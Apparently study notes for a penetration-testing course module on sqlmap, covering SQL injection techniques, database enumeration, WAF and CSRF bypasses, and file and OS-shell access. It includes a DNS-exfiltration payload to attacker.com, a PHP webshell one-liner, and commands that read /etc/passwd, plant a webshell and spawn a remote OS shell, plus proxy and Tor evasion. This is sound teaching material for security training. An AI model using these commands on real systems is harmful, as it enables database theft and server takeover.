---
title: "SQLMap Essentials"
description: "CPTS field notes for HTB Academy module 18, SQLMap Essentials: condensed concepts, exact commands and a cheat sheet."
---

## Overview
Automates everything covered manually in **SQL Injection Fundamentals** (17): detecting and exploiting SQL injection (all six technique types, "BEUSTQ"), enumerating databases/tables/columns/data, understanding/debugging sqlmap's own output and errors, fine-tuning the attack (prefix/suffix, level/risk, technique restriction, UNION tuning), bypassing web application protections (CSRF tokens, unique-value/calculated-parameter checks, IP blacklisting, WAFs via tamper scripts, chunked encoding/HTTP parameter pollution), and escalating to file read/write and a full interactive OS shell: all via the `sqlmap` tool instead of hand-crafted payloads.

## Key Concepts
- **What SQLMap does**: free/open-source Python tool (developed since 2006) that automates SQLi detection and exploitation: target connection, injection detection, DBMS fingerprinting, enumeration, optimization, WAF/IPS/IDS detection and bypass (tamper scripts), database content retrieval, file system access, and OS command execution. Broadest DBMS support of any SQLi tool (MySQL, Oracle, PostgreSQL, MSSQL, SQLite, IBM DB2, MariaDB, and dozens more).
- **The six SQLi technique types ("BEUSTQ")**: `sqlmap -hh` shows `--technique=TECH` (default `BEUSTQ`, i.e. all of them tried):
  - **B**oolean-based blind (e.g. `AND 1=1`): differentiates TRUE/FALSE by comparing response content/HTTP code/title; yields ~1 bit per request (~7–8 requests per character); the most common SQLi type in the wild.
  - **E**rror-based (e.g. `AND GTID_SUBSET(@@version,0)`): deliberately triggers a DBMS error that leaks query output in the error message itself; faster than blind techniques since it retrieves ~200-byte "chunks" per request (second only to UNION in speed).
  - **U**nion query-based (e.g. `UNION ALL SELECT 1,@@version,3`): appends a second query's results directly into the page response; fastest type, ideally pulling an entire table in one request.
  - **S**tacked queries (e.g. `; DROP TABLE users`), a.k.a. "piggy-backing": injecting an entirely separate statement after the vulnerable one; requires DB support for multiple statements per request (MSSQL/PostgreSQL support it by default; MySQL does not via the API in the same way).
  - **T**ime-based blind (e.g. `AND 1=IF(2>1,SLEEP(5),0)`): like boolean-based but differentiates TRUE/FALSE by response delay instead of content; used when boolean-based doesn't apply (e.g. non-query statements like INSERT/UPDATE/DELETE with no visible effect on rendering); considerably slower since TRUE responses must wait out the delay.
  - **Q**uery: inline queries (e.g. `SELECT (SELECT @@version) from`), embedding a query within the original; uncommon, needs a specific app coding style.
  - **Out-of-band** (e.g. `LOAD_FILE(CONCAT('\\\\',@@version,'.attacker.com\\README.txt'))`) is a separate, more advanced category (not part of BEUSTQ) used when all else is unsupported or too slow: exfiltrates data via DNS requests to an attacker-controlled domain, where SQLMap runs a listener to capture subdomain lookups encoding the actual response data.
- **Request input methods**: sqlmap can target a URL directly (`-u`), a raw HTTP request file (`-r`, easiest/most reliable for complex requests, captured from Burp via "Copy to file," or from a browser's "Copy Request Headers"), inline POST data (`--data`), or a copied cURL command (paste from DevTools' "Copy as cURL," then simply swap `curl` for `sqlmap`). SQLMap also parses JSON- and XML-formatted POST bodies "relaxed" (no strict schema needed): use `--data` for short bodies, `-r` for long/complex ones.
- **Injection point marking**: an asterisk (`*`) in `--data`, a request file, or any header/cookie value (e.g. `--cookie="id=1*"`) explicitly marks where sqlmap should inject, overriding its automatic parameter detection: essential when the vulnerable parameter isn't the obvious one, or to target a header instead of a GET/POST parameter.
- **Reading SQLMap's own output (log-message decoder)**: `target URL content is stable` = responses aren't noisy/changing, good for detection; `GET parameter 'id' appears to be dynamic` = the parameter's value affects the response (likely DB-linked): "static" here is a bad sign; `heuristic (basic) test shows ... might be injectable (possible DBMS: 'X')` = an intentionally-broken test value triggered a DBMS-specific error, not proof yet; `reflective value(s) found and filtering out` = part of the payload echoed back in the response and sqlmap is filtering that noise out; `appears to be ... injectable (with --string="x")` = sqlmap found a constant string that reliably distinguishes TRUE/FALSE, the most reliable kind of detection (no fuzzy comparison needed); `time-based comparison requires larger statistical model` = sqlmap is baselining normal response times before trusting a delay as a true positive; `'ORDER BY' technique appears to be usable` = a fast heuristic for UNION column-count via binary search; `parameter is vulnerable` = confirmed, real finding; the final injection-point block (type/title/payload per technique) is proof of exploitability; fetched data is cached under `~/.sqlmap/output/<target>/` (or `~/.local/share/sqlmap/output/...`) so future runs against the same target reuse session data and avoid re-detection.
- **Debugging/error-handling options**: `--parse-errors` prints parsed DBMS error messages inline as they occur (useful when something isn't being detected as expected); `-t <file>` logs the entire raw HTTP request/response traffic to a file for manual inspection; `-v <0-6>` raises verbosity (level 6 prints full traffic in real time, including `[TRAFFIC OUT]`/`[TRAFFIC IN]` blocks); `--proxy` routes all SQLMap traffic through an intercepting proxy (e.g. Burp) so individual requests can be manually replayed/inspected there too.
- **Attack tuning: prefix/suffix**: every payload has a *vector* (the actual SQL code, e.g. `UNION ALL SELECT 1,2,VERSION()`) and *boundaries* (prefix/suffix needed to fit it into the vulnerable statement, e.g. `'<vector>-- -`). `--prefix`/`--suffix` override sqlmap's automatic boundary guesses for unusual query structures (e.g. `--prefix="%'))" --suffix="-- -"` for a query wrapped in `LIKE (('...'))`.
- **Attack tuning, `--level`/`--risk`**: `--level` (1–5, default 1) expands the *set of boundaries and vectors* tried, based on their likelihood of success, level 1 tries ~72 payloads per parameter by default, level 5 + risk 3 can try ~7,865; `--risk` (1–3, default 1) expands vectors based on potential *danger to the target* (e.g. risk 3 includes payloads that could modify data or cause heavier load, including OR-based payloads useful for login-page SQLi but riskier against statements that actually write data). Use `-v 3`+ to see the actual `[PAYLOAD]` lines being tried at a given level/risk for comparison. Default settings are tuned to be fast/safe; raise them deliberately when nothing is found, not as a blanket default.
- **Attack tuning, narrowing detection signals**: `--code=200` fixates TRUE-response detection to a specific HTTP status code; `--titles` compares only the `<title>` tag; `--string="success"` fixates on one known literal string that appears only in TRUE responses (most reliable, bypasses fuzzy comparison entirely); `--text-only` strips all HTML tags/scripts and compares only visible text, all useful against noisy/dynamic pages where automatic response-diffing is unreliable.
- **Attack tuning, restricting technique/UNION specifics**: `--technique=BEU` (etc.) restricts testing to specific technique letters, useful to skip slow/risky techniques (e.g. time-based causing timeouts) or force a specific one (e.g. `--technique=E` when UNION fails to return output in practice). `--union-cols=N` manually specifies the known UNION column count (skips auto-detection); `--union-char='a'` overrides the default NULL/integer filler when it's incompatible with expected result types; `--union-from=<table>` supplies a required `FROM` clause appendix for DBMSes (e.g. Oracle) that mandate one in a UNION SELECT, when the DBMS couldn't be auto-detected yet.
- **Database enumeration mechanics**: SQLMap ships a `queries.xml` per-DBMS reference, e.g. for MySQL, `--banner` -> `VERSION()`, `--current-user` -> `CURRENT_USER()`, `--current-db` -> `DATABASE()`, `--is-dba` -> checks `super_priv` in `mysql.user`. Each lookup has both an *inband* query variant (used for UNION/error-based, where results return directly) and a *blind* variant (row-by-row/bit-by-bit extraction for blind techniques), this is why blind SQLi enumeration is so much slower per item.
- **Standard enumeration flow**: `--banner --current-user --current-db --is-dba` for a fast overview -> `--tables -D <db>` for table names -> `--dump -T <table> -D <db>` to pull everything, or `-C col1,col2` to narrow columns, `--start`/`--stop` to narrow rows by position, `--where="condition"` to filter rows by an actual SQL condition -> `--schema` for a full cross-database table/column structure overview in one shot -> `--search -T <keyword>` / `--search -C <keyword>` to fuzzy-find tables/columns by name (e.g. everything matching `user` or `pass`) across every database, prompting to dump matches directly.
- **Automatic password handling**: when a dumped column looks like a password hash, SQLMap offers an immediate dictionary-based cracking attempt (own ~1.4M-entry wordlist, multi-process, ~31 supported hash algorithms), often cracks non-random passwords on the spot. `--passwords` specifically targets DB-internal (connection-level) credential tables rather than application data tables. `--dump` with no `-T` pulls an entire database; `--dump-all` (ideally with `--exclude-sysdbs`) pulls everything from every database, `--all --batch` runs the full enumeration unattended but can take a very long time and still needs manual review of the output files afterward.
- **Root (DB) vs root (OS)**: a DB user named `root` with DBA rights is a database-context superuser only, it does not inherently mean OS-level root; OS-level file/command access still depends on separate file privileges (`FILE` in MySQL) and OS permissions on the account running the DBMS process.
- **Bypassing protections, anti-CSRF tokens**: `--csrf-token=<param_name>` tells SQLMap to parse each response for a fresh token value and automatically substitute it into the next request (also auto-detected/prompted for common param names containing `csrf`/`xsrf`/`token`).
- **Bypassing protections, unique-value and calculated-parameter checks**: `--randomize=<param>` sends a fresh random value for a parameter on every request (defeats simple uniqueness/replay checks without needing to parse page content like CSRF handling does); `--eval="<python code>"` runs arbitrary Python just before each request is sent, e.g. recomputing an MD5 digest of another parameter's value so a derived/calculated parameter stays valid across requests.
- **Bypassing protections, IP concealment**: `--proxy=<url>` routes through a single proxy (e.g. SOCKS4); `--proxy-file=<file>` rotates through a list, skipping ahead on failures/blacklisting; `--tor` auto-detects a local Tor SOCKS proxy (port 9050/9150) for anonymization through Tor exit nodes; `--check-tor` confirms Tor is actually being used by querying `check.torproject.org`.
- **Bypassing protections, WAF detection/bypass**: SQLMap sends a deliberately malicious-looking payload on a nonexistent parameter early in a run to detect a WAF (e.g. ModSecurity often responds `406 Not Acceptable`); on detection, it uses the `identYwaf` library (80+ WAF signatures) to identify which one; `--skip-waf` skips this check entirely to reduce noise. `--random-agent` defeats simple User-Agent blacklisting of SQLMap's own default signature string.
- **Tamper scripts**: Python scripts that transform the outgoing payload just before sending, to evade naive filters/WAFs, chained via `--tamper=script1,script2,...` (priority-ordered automatically so SQL-syntax-aware scripts don't conflict with purely cosmetic ones); `--list-tampers` shows all available scripts with descriptions. Common ones: `between` (replaces `>`/`=` with `NOT BETWEEN`/`BETWEEN` forms), `randomcase` (randomizes keyword casing, e.g. `SEleCt`), `space2comment`/`space2dash`/`space2hash`/`space2plus` (replace spaces with various comment/encoding tricks to dodge space-based filters), `base64encode`, `charencode`/`percentage` (percent-encode each character), `equaltolike` (swap `=` for `LIKE`), `symboliclogical` (swap `AND`/`OR` for `&&`/`||`). Custom tamper scripts can be written for unusual cases (e.g. second-order SQLi).
- **Other evasion mechanisms**: `--chunked` uses HTTP chunked transfer-encoding to split the POST body so blacklisted SQL keywords get split across chunks invisibly to naive filters; HTTP Parameter Pollution (HPP) splits a payload across multiple same-named parameters (e.g. `?id=1&id=UNION&id=SELECT...`) that some platforms (e.g. classic ASP) silently concatenate back together.
- **File read**: in MySQL, reading requires the `FILE` privilege plus (conceptually) `LOAD DATA LOCAL INFILE '/path' INTO TABLE ...` style access, `--is-dba` first confirms DBA status (a non-DBA attempt returns `no data retrieved`); `--file-read "/path"` automates the read, falls back between techniques automatically (sqlmap may warn to try `--no-cast`/`--hex` on retrieval problems), prompts to confirm the download, and saves a local copy under the session output directory, verifying size match against the remote file.
- **File write**: much more restricted by design, in MySQL, `secure_file_priv` must not block the write, `FILE` privilege is required, and the OS user running MySQL needs actual write access to the target directory. `--file-write "localfile" --file-dest "/remote/path"` automates `INTO OUTFILE`-style writes; a classic use is writing a one-line PHP webshell (`<?php system($_GET["cmd"]); ?>`) into the discovered/guessed webroot, then hitting it directly via `curl` with a `cmd=` parameter for command execution.
- **`--os-shell`**: fully automates getting an interactive OS shell through the injection, may write a shell file, write SQL functions that run commands and capture output (MySQL user-defined functions/UDFs, e.g. `sys_exec`/`sys_eval`), or use a DBMS's native command-exec features (e.g. MSSQL's `xp_cmdshell`). It first tries SQLMap's default technique preference and may return "No output" if that technique can't reliably retrieve command results (e.g. UNION-based failing silently), forcing `--technique=E` (error-based) or another technique that supports direct output retrieval often succeeds where the default attempt didn't. It also prompts for the web app's language (PHP/ASP/ASPX/JSP) and tries common/custom/brute-forced webroot locations to upload a file stager + backdoor, all of this is skipped/auto-chosen with `--batch`.

## Tools & Commands
Official module cheatsheet plus commands demonstrated across all sections:

### Help

```
sqlmap -h                                                                       # basic help menu
sqlmap -hh                                                                      # advanced help menu
```

### Specifying the request

```
sqlmap -u "http://www.example.com/vuln.php?id=1" --batch                       # run unattended (GET parameter)
sqlmap 'http://www.example.com/' --data 'uid=1&name=test'                      # POST request
sqlmap 'http://www.example.com/' --data 'uid=1*&name=test'                     # POST, explicit injection point marker (*)
sqlmap -r req.txt                                                               # pass a raw HTTP request file (e.g. from Burp -- Copy to file)
sqlmap 'http://www.example.com/?id=1' -H 'User-Agent: ...' --compressed -H 'Connection: keep-alive'   # pasted "Copy as cURL" with curl swapped for sqlmap
sqlmap ... --cookie='PHPSESSID=ab4530f4a7d10448457fa8b0eadac29c'                # specify a cookie header
sqlmap ... -H='Cookie:PHPSESSID=ab4530f4a7d10448457fa8b0eadac29c'               # equivalent, via -H
sqlmap -u www.target.com --data='id=1' --method PUT                             # specify a PUT request
sqlmap ... --cookie="id=1*"                                                     # inject via a header/cookie value instead of a parameter
sqlmap --random-agent ...                                                       # randomize User-Agent (evade default-signature blacklisting)
sqlmap --mobile ...                                                             # imitate a smartphone User-Agent
```

### Logging / verbosity / debugging

```
sqlmap -u "..." --parse-errors                                                 # print parsed DBMS error messages inline
sqlmap -u "http://www.target.com/vuln.php?id=1" --batch -t /tmp/traffic.txt     # store all traffic to a file
sqlmap -u "http://www.target.com/vuln.php?id=1" -v 6 --batch                    # set verbosity level (0-6; 6 = full real-time traffic)
sqlmap -u "..." --proxy="http://127.0.0.1:8080"                                 # route all traffic through a proxy (e.g. Burp) for manual inspection
```

### Payload tuning

```
sqlmap -u "www.example.com/?q=test" --prefix="%'))" --suffix="-- -"             # specify a payload prefix/suffix
sqlmap -u www.example.com/?id=1 -v 3 --level=5                                  # extend tested boundaries/vectors (see [PAYLOAD] lines at -v 3+)
sqlmap -u www.example.com/?id=1 --level=5 --risk=3                              # max level/risk (more injection points tested, more aggressive payloads, up to ~7865 payloads)
sqlmap -u "..." --code=200                                                      # fixate TRUE detection to a specific HTTP status code
sqlmap -u "..." --titles                                                        # compare only <title> tag content
sqlmap -u "..." --string="success"                                              # fixate detection on one known literal string
sqlmap -u "..." --text-only                                                     # strip HTML, compare only visible text
sqlmap -u "..." --technique=BEU                                                 # restrict to specific technique letters (B/E/U/S/T/Q)
sqlmap -u "..." --union-cols=17                                                 # manually specify known UNION column count
sqlmap -u "..." --union-char='a'                                                # override default NULL/integer UNION filler value
sqlmap -u "..." --union-from=users                                              # supply a required FROM appendix (e.g. for Oracle)
```

### Database enumeration

```
sqlmap -u "http://www.example.com/?id=1" --banner --current-user --current-db --is-dba    # basic DB fingerprint/enum
sqlmap -u "http://www.example.com/?id=1" --tables -D testdb                                # table enumeration
sqlmap -u "http://www.example.com/?id=1" --dump -T users -D testdb                         # dump a whole table
sqlmap -u "http://www.example.com/?id=1" --dump -T users -D testdb -C name,surname         # dump specific columns
sqlmap -u "http://www.example.com/?id=1" --dump -T users -D testdb --start=2 --stop=3      # dump specific row range (by position)
sqlmap -u "http://www.example.com/?id=1" --dump -T users -D testdb --where="name LIKE 'f%'"   # conditional dump
sqlmap -u "http://www.example.com/?id=1" --dump -D testdb                                  # dump an entire database (all tables)
sqlmap -u "http://www.example.com/?id=1" --dump-all --exclude-sysdbs                        # dump everything except system DBs
sqlmap -u "http://www.example.com/?id=1" --dump-format=HTML                                 # alternate output format (default CSV; also SQLite)
sqlmap -u "http://www.example.com/?id=1" --schema                                           # full schema enumeration (tables + column types, all DBs)
sqlmap -u "http://www.example.com/?id=1" --search -T user                                  # search for matching table names
sqlmap -u "http://www.example.com/?id=1" --search -C pass                                  # search for matching column names
sqlmap -u "http://www.example.com/?id=1" --passwords --batch                               # dump DB-user credential tables + attempt to crack hashes
sqlmap -u "http://www.example.com/?id=1" --all --batch                                     # full automated enumeration of everything (slow, review output manually)
```

### Bypassing protections

```
sqlmap -u "http://www.example.com/" --data="id=1&csrf-token=WfF1szMUHhiokx9AHFply5L2xAOfjRkE" --csrf-token="csrf-token"   # handle anti-CSRF tokens automatically
sqlmap -u "http://www.example.com/?id=1&rp=29125" --randomize=rp --batch                    # send a fresh random value for a parameter each request
sqlmap -u "http://www.example.com/?id=1&h=c4ca4238a0b923820dcc509a6f75849b" --eval="import hashlib; h=hashlib.md5(id).hexdigest()" --batch   # recompute a calculated/derived parameter per request
sqlmap -u "..." --proxy="socks4://177.39.187.70:33283"                                      # route through a single proxy (conceal IP)
sqlmap -u "..." --proxy-file=proxies.txt                                                    # rotate through a list of proxies
sqlmap -u "..." --tor --check-tor                                                           # route through Tor + verify it's actually working
sqlmap -u "..." --skip-waf                                                                  # skip the WAF-detection heuristic test
sqlmap --list-tampers                                                                        # list all available tamper scripts (WAF/filter evasion)
sqlmap -u "..." --tamper=between,randomcase                                                 # chain tamper scripts (priority-ordered automatically)
sqlmap -u "..." --chunked                                                                   # use HTTP chunked transfer-encoding to split blacklisted keywords
```

### Privileges and file system access

```
sqlmap -u "http://www.example.com/case1.php?id=1" --is-dba                                  # check for DBA (admin) privileges
sqlmap -u "http://www.example.com/?id=1" --file-read "/etc/passwd"                           # read a local file via the DB
sqlmap -u "http://www.example.com/?id=1" --file-write "shell.php" --file-dest "/var/www/html/shell.php"   # write a file (e.g. webshell) via the DB
sqlmap -u "http://www.example.com/?id=1" --os-shell                                          # spawn an interactive OS shell through the injection
sqlmap -u "http://www.example.com/?id=1" --os-shell --technique=E                            # force a technique that supports output retrieval (e.g. when default UNION attempt returns "No output")
```

## Enumeration
`--banner --current-user --current-db --is-dba` for a fast overview, then `--tables -D <db>` -> `--dump -T <table> -D <db>` (optionally `-C`/`--start`/`--stop`/`--where` to narrow), or `--schema` for a full cross-database structure view in one shot, or `--search -T`/`-C` to fuzzy-find tables/columns by keyword across every database: all automating the exact manual `INFORMATION_SCHEMA` workflow from SQL Injection Fundamentals (17).

## Exploitation / Technique Walkthrough
1. Capture/identify the vulnerable request (ideally as a raw request file from a proxy, or a pasted "Copy as cURL," for reliability with cookies/headers/CSRF tokens).
2. Run a baseline sqlmap scan to confirm injection; read the log output carefully (dynamic parameter, heuristic DBMS guess, reflective filtering, final injection-point summary); raise `--level`/`--risk` if nothing is found initially, and use `-v 3`+ to compare actual payloads tried.
3. If protections are present, layer in the relevant bypass: `--csrf-token` for anti-CSRF forms, `--randomize`/`--eval` for uniqueness/derived-parameter checks, `--tamper` scripts (checked via `--list-tampers`) for a detected WAF, `--random-agent`/`--proxy`/`--tor` for IP/UA blacklisting.
4. Enumerate: `--banner --current-user --current-db --is-dba` -> `--tables -D <db>` -> `--dump -T <table> -D <db>` (narrow with `-C`/`--where`/`--start`/`--stop` as needed), or `--schema`/`--search` for broader discovery; let SQLMap auto-offer dictionary cracking on any detected password hashes.
5. Check `--is-dba` and file-related privileges before attempting `--file-read`/`--file-write`.
6. If file write succeeds and lands in the web root, either hit the written webshell manually (`curl ...?cmd=...`) or use `--os-shell` for a fully automated interactive shell: retry with an explicit `--technique=E` (or another) if the default attempt silently returns no output.

## Privilege Escalation Notes
`--os-shell` (or a manually written/triggered webshell via `--file-write`) is the direct SQLi->RCE escalation path; what happens after landing that shell is covered in **Linux Privilege Escalation** (25) / **Windows Privilege Escalation** (26).

## Cheat Sheet / Quick Reference
- Prefer `-r req.txt` (a saved raw request) or a pasted "Copy as cURL" over bare `-u`/`--data` for anything with cookies, custom headers, or CSRF tokens: much more reliable.
- Default technique set is `BEUSTQ` (all six); restrict with `--technique=` to skip slow/risky ones (time-based causing timeouts) or force one that actually returns usable output (classic fix when `--os-shell`'s default UNION attempt gives "No output", retry with `--technique=E`).
- Bump `--level=5 --risk=3` before concluding a target "isn't injectable": default level/risk only tries ~72 of a possible ~7,865 payloads.
- `--batch` for every automated/scripted run: avoids hanging on interactive prompts (dictionary choice, webroot location, etc.).
- `--csrf-token` is essential against any form with anti-CSRF protection, or every single request will be rejected before even reaching the injection logic; `--randomize`/`--eval` cover uniqueness/calculated-parameter variants of the same problem.
- `--schema` and `--search -T`/`-C` are fast ways to get oriented in a large/unfamiliar database without guessing table/column names first.
- Check `--is-dba` before investing time in `--file-read`/`--file-write` attempts: a non-DBA user simply returns no data.

## Related HTB Machines / Labs
- Module's own Skills Assessment: given a web app with basic protection mechanisms, find and exploit the SQLi vulnerability with SQLMap to retrieve the flag.

## Gotchas & Lessons Learned
- Running sqlmap with high `--risk` against a production-like target can cause heavier load or even data modification (OR-based payloads can affect non-SELECT statements): confirm this is acceptable within the engagement's scope/rules before cranking it up outside a lab.
- Tamper scripts can slow a scan down significantly when many are combined: pick ones relevant to the specific WAF/filter observed (via `--list-tampers` + the WAF identification sqlmap already attempted) rather than applying all of them blindly.
- A DB user named `root`/DBA does not automatically mean OS-level root: file read/write and command execution still depend on separate privilege checks (`FILE`, `secure_file_priv`, OS directory permissions).
- `--os-shell`'s default technique choice can silently fail to retrieve command output ("No output") even when the shell mechanism itself works: don't assume failure; retry with an explicit `--technique=E` or another technique before giving up.
- SQLMap caches session/output data per target under its output directory: later re-runs against the same target reuse this, which speeds things up but can also mean stale assumptions persist if the target changes; delete the session folder to force a fresh detection run if needed.
